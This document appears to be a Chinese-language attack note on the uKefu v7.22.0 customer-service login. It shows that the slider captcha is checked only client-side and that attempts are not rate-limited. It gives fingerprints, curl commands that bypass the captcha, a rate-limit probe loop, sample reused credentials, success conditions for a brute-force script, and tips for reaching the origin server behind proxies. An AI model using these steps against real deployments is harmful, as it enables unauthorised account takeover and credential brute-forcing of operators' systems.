# 优客服 uKefu v7.22.0 登录滑块仅前端校验 + 无频率限制

## 指纹
- `X-Application-Context: application:8081`（Spring Boot）
- `Server: gocache`（前置）
- 静态资源带 `?v=7.22.0`
- `<title>在线客服系统</title>`，登录表单 `action=/login.html`，含 `jq-slideVerify` 滑块

## 1. 取登录页
```bash
curl -sk --noproxy '*' --resolve <HOST>:9000:<ORIGIN_IP> \
  'https://<HOST>:9000/login' -o login.html -w '%{http_code} %{size_download}\n'
# 实测回显：200 11230
```
滑块只在前端 `checkForm` 里校验，页面里没有任何随表单一并提交的验证码 token 字段（无 `captcha` / `slideToken` / `verifyToken` 之类隐藏域需要解）。

## 2. 判据探针：不带任何验证码字段打一次错口令
```bash
curl -sk --noproxy '*' --resolve <HOST>:9000:<ORIGIN_IP> \
  'https://<HOST>:9000/login.html' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=admin&password=zzq9x7wrongA1&clientip=1.1.1.1' \
  -w '\n[%{http_code} %{size_download}]\n'
```
实测回显：
```
HTTP/1.1 200
X-Application-Context: application:8081
...(11334 bytes)
layer.alert("账号或密码错误，请重新填写")
```
→ 服务端执行了口令比对（不是拒绝请求、不是要求先过验证码），滑块未在服务端校验。

## 3. 限速判据：连续 4 次随机用户名
```bash
for i in 1 2 3 4; do
  curl -sk --noproxy '*' --resolve <HOST>:9000:<ORIGIN_IP> \
    'https://<HOST>:9000/login.html' \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "username=zzq9x7r$i&password=x" -o /dev/null -w '%{http_code} '
done; echo
```
实测回显：`200 200 200 200` —— 无 429、无锁定、无验证码挑战。

## 4. 双基线（确认无用户名枚举分叉）
| 输入 | 状态码 | 大小 | 文案 | 耗时 |
|---|---|---|---|---|
| admin + 随机错口令 | 200 | 11334 | 账号或密码错误，请重新填写 | 0.135–0.153s |
| 随机用户名 + 同一错口令 | 200 | 11334 | 账号或密码错误，请重新填写 | 0.135–0.153s |

无存在/不存在分叉，爆破时不能用响应区分账号是否存在；但同样意味着错误尝试不会泄露任何信息给防守方以外的判据。

## 5. 有界凭据复用（实测零命中，仅作对照）
```
admin:99Kim@123
lan:password123
mai:password123
tuan:password123
admin:password123
```
全部返回 200/11334B 同一错误页。说明该资产的缺陷本体是**防护缺失**，不是已有弱口令。

## 6. 成功信号
正确口令不会命中上面那条 `layer.alert` 错误文案，而是 `302` 跳后台首页并下发会话 cookie。
爆破脚本判定条件建议：`状态码 == 302` 或 `size != 11334 && 正文不含 账号或密码错误`。
**不要用 200 判成功 —— 失败也是 200。**

## 7. 失败/踩坑
- 漏 `--noproxy '*'` → 命中本机代理页，误判页面结构变化。
- 只用 Host 头不做 `--resolve` → SNI=IP，前置断 TLS 或落到默认 vhost。
- 开 `-L` 跟随跳转 → 成功态的 302 被吃掉，看不到跳转信号。
- 目标若返回「请拖动滑块完成验证」/「验证码错误」→ 补丁已打，此路不通。
- 同一 Spring Boot 8081 可能被 8090/9010/9020 等多端口反代，逐个试，取响应头 `X-Application-Context` 一致的即为同一后端。